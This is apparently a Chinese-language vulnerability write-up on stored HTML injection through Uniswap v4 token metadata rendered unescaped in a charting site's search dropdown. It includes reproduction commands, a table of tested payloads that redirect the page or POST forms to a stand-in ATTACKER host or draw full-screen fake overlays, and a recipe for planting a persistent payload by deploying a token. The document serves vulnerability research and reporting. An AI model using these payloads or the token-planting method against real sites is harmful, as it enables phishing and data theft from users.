# 第三方数据源 → 客户端 dangerouslySetInnerHTML：存储型 HTML 注入

## 适用面
站点把「外部可写的数据源」（链上代币元数据、交易所/第三方目录、用户昵称等）原样存库，前端用 `dangerouslySetInnerHTML`/`innerHTML` 渲染。本例：品种搜索索引收录 Uniswap v4 代币 description（代币名由部署者任意指定，平台收录时不转义），chart 页搜索下拉直接当 HTML 渲染。

## 复现（匿名，无需账号）
```bash
# ① 数据源侧：确认服务端记录里存在原始 < >
curl -sS --noproxy '*' \
 'https://<symbol-search-host>/symbol_search/v3/?text=UDTF&hl=1&exchange=&lang=en&search_type=crypto&domain=production&sort_by_country=1'
# → 200 {"symbol":"<em>UDTF</em>WETH_0F773B",
#   "description":"<UDTF> UNITED DIVIDEND TRUST FUND / Wrapped Ether on Base (0x...)",
#   "exchange":"Uniswap v4 Base","provider_id":"uniswap4"}

# ② 全量目录普查（证明注入源是链上元数据而非正规交易所数据）
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
 -d '{"markets":["crypto"],"columns":["name","description","exchange"],"range":[0,1000]}' \
 'https://<scanner-host>/crypto/scan'
# → 65474 条中仅 3 条 description 含 < >，全部 Uniswap v4 Base/BNB；
#   america/forex/cfd/futures/bonds 全量 0 条
```

```python
# ③ 消费端渲染验证（必须真实浏览器，SPA 客户端渲染）
# Playwright: goto https://<www-host>/chart/?symbol=NASDAQ:AAPL
# 点击 [data-name="add-symbol-button"] → 输入 UDTF → 等 6s
len(page.eval_on_selector_all('udtf', 'els => els'))     # → 2
# DOM: <span class="descriptionMain-..."><udtf> UNITED DIVIDEND TRUST FUND / ... </udtf></span>
```

## 判据
DOM 中生成**真实元素**（`querySelectorAll('<tag>').length > 0`），而非转义文本；同一元素内服务端高亮 `<em>` 也是真实元素，可作对照。只看接口 JSON 里的尖括号不算成立。

## 能力上限：无脚本，但 HTML 本身足够做钓鱼/跳板（实测逐变体）
CSP 实测原文：`script-src` 白名单 + blob: + 'wasm-unsafe-eval' + 'nonce-…'，**无 'unsafe-inline'**；`object-src 'none'`；`base-uri 'none'`；`default-src 'self' https: data: blob: wss: 'unsafe-inline'`。

| payload 落进 description | 结果 |
|---|---|
| `<meta http-equiv="refresh" content="0;url=https://ATTACKER/">` | **顶层整页跳转**，无需点击/确认；验证者收到 GET，`Cookie=None` |
| `<form action="https://ATTACKER/form" method="post">` + 诱饵按钮 | 点击后向验证者 **POST 任意内容**，带 `Origin: https://<victim>`，`Cookie=None` |
| `<style>#x{position:fixed;inset:0;width:100vw;height:100vh;z-index:2147483647}</style><div id=x>` 或行内 `style` | 1440x900 全屏覆盖，`elementFromPoint` 命中覆盖层（点击劫持式 UI 伪造） |
| `<iframe src="https://ATTACKER/p" style="position:fixed;inset:0;z-index:...">` | 页面 frames 含攻击者页，可全屏显示伪造界面 |
| `<img>` / `<video>` / `<link rel=stylesheet href=...>` | 均可加载（外链 CSS 生效：document.styleSheets 出现） |
| `<script>window.x=1</script>`、`<img src=x onerror=...>`、`<script src=...>`、`<object data=...>`、iframe `srcdoc` 脚本 | **全部被拦，验证域零请求**；console 报 `script-src` / `object-src 'none'` 违规 |
| `<base href="https://ATTACKER/">` | 被拦：`base-uri 'none'`，document.baseURI 不变 |

结论：**存储型 HTML 注入（medium）**，可强制整页跳转 + 表单外发 + 全屏 UI 伪造；仍不能执行脚本、不能读 cookie、不能改 baseURI，未取得任何会话数据。定级与报告措辞不要写成 output encoding validation / 会话劫持。

## 任意 HTML 的自建投递
该数据源无许可：在 Base 链部署任意名称 ERC-20 → 建 Uniswap v4 池 → 等平台收录后即成为持久注入点（本例用现网已收录的 `<UDTF>` 复现，未自行部署）。

## 失败原因
- 浏览器没加载完 chunk 就读 DOM；搜索下拉需先打开 chart 再点 add-symbol 按钮。
- 用 curl 抓页面 HTML 找不到注入点（SPA 客户端渲染，接口与渲染分属不同 host）。
- 目标 CSP 严格时别硬写 output encoding validation；先读 `script-src` 有无 'unsafe-inline' 与非 nonce 脚本入口。
- 落 payload 时不要用真实链上资产做实验：用本地 HTTPS mock 以同 schema 返回相同 description 字段，sink 与渲染路径仍是真实前端。